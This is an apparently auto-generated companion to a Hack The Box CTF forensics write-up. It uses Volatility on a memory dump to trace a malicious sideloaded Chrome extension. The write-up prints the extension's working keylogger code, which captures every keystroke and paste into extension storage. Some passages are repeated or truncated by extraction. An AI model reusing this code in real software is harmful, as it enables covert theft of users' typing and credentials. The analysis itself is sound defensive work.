# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-697E29EB626A8696`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: forensics/Stealth Invasion/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Stealth%20Invasion/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `memory_forensics`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

Stealth Invasion 03th March 2024 Prepared By: c4n0pus Challenge Author(s): c4n0pus Difficulty: Easy Classification: Official

## Concept

Stealth Invasion 03th March 2024 Prepared By: c4n0pus Challenge Author(s): c4n0pus Difficulty: Easy Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- N/A

## Tools

strings, file, volatility

## Phases

### analysis: A1: 4080

We can use the windows.list Volatility plugin to enumerate the processes, along with the --filters arguments to clean up the output a bit: We can see the original process has a PID of 4080 and every other subsequent process is a child of that.

```bash
$> vol -f memdump.elf --filters "ImageFileName,chrome.exe" windows.pslist

Volatility 3 Framework 2.23.0
Progress:  100.00		PDB scanning finished
PID	PPID	ImageFileName	Offset(V)	Threads	Handles	SessionId	Wow64	CreateTime	ExitTime	File output

4080	5296	chrome.exe	0xa708c729e0c0	48	-	1	False	2025-03-13 17:01:04.000000 UTC	N/A	Disabled
2736	4080	chrome.exe	0xa708c74560c0	11	-	1	False	2025-03-13 17:01:04.000000 UTC	N/A	Disabled
5688	4080	chrome.exe	0xa708c6cf4080	18	-	1	False	2025-03-13 17:01:04.000000 UTC	N/A	Disabled
7504	4080	chrome.exe	0xa708c6b19080	24	-	1	False	2025-03-13 17:01:04.000000 UTC	N/A	Disabled
1220	4080	chrome.exe	0xa708c7514080	9	-	1	False	2025-03-13 17:01:04.000000 UTC	N/A	Disabled
4612	4080	chrome.exe	0xa708c7230080	15	-	1	False	2025-03-13 17:01:05.000000 UTC	N/A	Disabled
8036	4080	chrome.exe	0xa708caec6080	13	-	1	False	2025-03-13 17:01:08.000000 UTC	N/A	Disabled
1368	4080	chrome.exe	0xa708c6594080	14	-	1	False	2025-03-13 17:01:11.000000 UTC	N/A	Disabled
```

**Expected:** output a bit: We can see the original process has a PID of 4080 and every other subsequent process is a child of that.

### analysis: A2: malext

For that we can use the windows.filescan plugin, in order to enumerate all the cached files: We can find a folder called malext and inside it contains the malicious Chrome Extension

**Expected:** $> vol -f memdump.elf windows.filescan | rg -Fi "desktop\\"
0xa708c7697e20  \Users\Public\Desktop\desktop.inished
0xa708c769d410	\Users\selene\Desktop\Microsoft Edge.lnk
0xa708c76b5790	\Users\selene\Desktop\desktop.ini
0xa708c76d38d0	\Users\Public\Desktop\Google Chrome.lnk
[REDACTED]
0xa708c8d9ec30	\Users\selene\Desktop\malext\background.js
0xa708c8d9fef0	\Users\selene\Desktop\malext\manifest.json
0xa708c8da14d0	\Users\selene\Desktop\malext\rules.json
0xa708c8da1e30	\Users\selene\Desktop\malext\content-script.js
0xa708ca379980	\Users\selene\Desktop\malext\_metadata\generated_indexed_rulesets\_ruleset1

### analysis: A3: nnjofihdjilebhiiemfmdlpbdkbjcpae

ow this is a little tricky, because the extension is not downloaded through the Web Store, it does not reside in the normal User Data/Default/Extensions directory. Let's examine the the background.js file. In order to extract it, we can use windows.dumpfiles with the argument --virtaddr and specify the adress of the cached file. When the script is loaded, it adds a listener and connects to a port, if the port name is conn then it goes on to establish another listener on that port for messages. O

```js
function addLog(s) {
    if (s.length != 1 && s !== "Enter" && !s.startsWith("PASTE"))  {
        s = `|${s}|`;
    } else if (s === "Enter" || s.startsWith("PASTE")) {
        s = s + "\r\n";
    }
    chrome.storage.local.get(["log"]).then((data) => {
        if (!data.log) {
            data.log = "";
        }
        data.log += s;
        chrome.storage.local.set({ 'log': data.log });
    });
}

chrome.runtime.onConnect.addListener((port) => {
    console.assert(port.name === "conn");
    console.log("v1.2.1");

    port.onMessage.addListener( ({ type, data }) => {
        if (type === 'key') {
            addLog(data);
        } else if (type == 'paste') {
            addLog('PASTE:' + data);
        }
    });
});

chrome.runtime.onMessage.addListener(
    function(request, sender, sendResponse) {
        if (request.check === "replace_html" && chrome.storage.local.get("replace_html")) {
            sendResponse({ url: chrome.storage.local.get('replace_html_url')});
        }
    }
);
```

### analysis: A3: nnjofihdjilebhiiemfmdlpbdkbjcpae (command 2)

ow this is a little tricky, because the extension is not downloaded through the Web Store, it does not reside in the normal User Data/Default/Extensions directory. Let's examine the the background.js file. In order to extract it, we can use windows.dumpfiles with the argument --virtaddr and specify the adress of the cached file. When the script is loaded, it adds a listener and connects to a port, if the port name is conn then it goes on to establish another listener on that port for messages. O

```js
var conn = chrome.runtime.connect({ name: "conn" });
chrome.runtime.sendMessage('update');

(async () => {
    const response = await chrome.runtime.sendMessage({ check: "replace_html" });
    console.log(response)
})();

chrome.runtime.sendMessage('replace_html', (response) => {
    conn.postMessage({ "type": "check", "data": "replace_html" });
});

document.addEventListener("keydown", (event) => {
    const key = event.key;
    conn.postMessage({ "type": "key", "data": key });
    return true;
});

document.addEventListener("paste", (event) => {
    let paste = event.clipboardData.getData("text/plain");
    conn.postMessage({ "type": "paste", "data": paste });
    return true;
});⏎
```

### analysis: A3: nnjofihdjilebhiiemfmdlpbdkbjcpae (command 3)

ow this is a little tricky, because the extension is not downloaded through the Web Store, it does not reside in the normal User Data/Default/Extensions directory. Let's examine the the background.js file. In order to extract it, we can use windows.dumpfiles with the argument --virtaddr and specify the adress of the cached file. When the script is loaded, it adds a listener and connects to a port, if the port name is conn then it goes on to establish another listener on that port for messages. O

```bash
$> vol -f memdump.elf windows.filescan | rg -Fi "\\Default\\Local Extension Settings\\"

0xa708c8830c80  \Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae\LOG
0xa708c8dd5be0	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae\MANIFEST-000001
0xa708c8dda230	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae\CURRENTdbtmp
0xa708c8f2b500	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae
0xa708c8f2d760	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae
0xa708cab9a2c0	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae\LOG
0xa708caba14d0	\Users\selene\AppData\Local\Google\Chrome\User Data\Default\Local Extension Settings\nnjofihdjilebhiiemfmdlpbdkbjcpae\000003.log
```

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `forensics/Stealth Invasion/README.md`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/forensics/Stealth%20Invasion/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
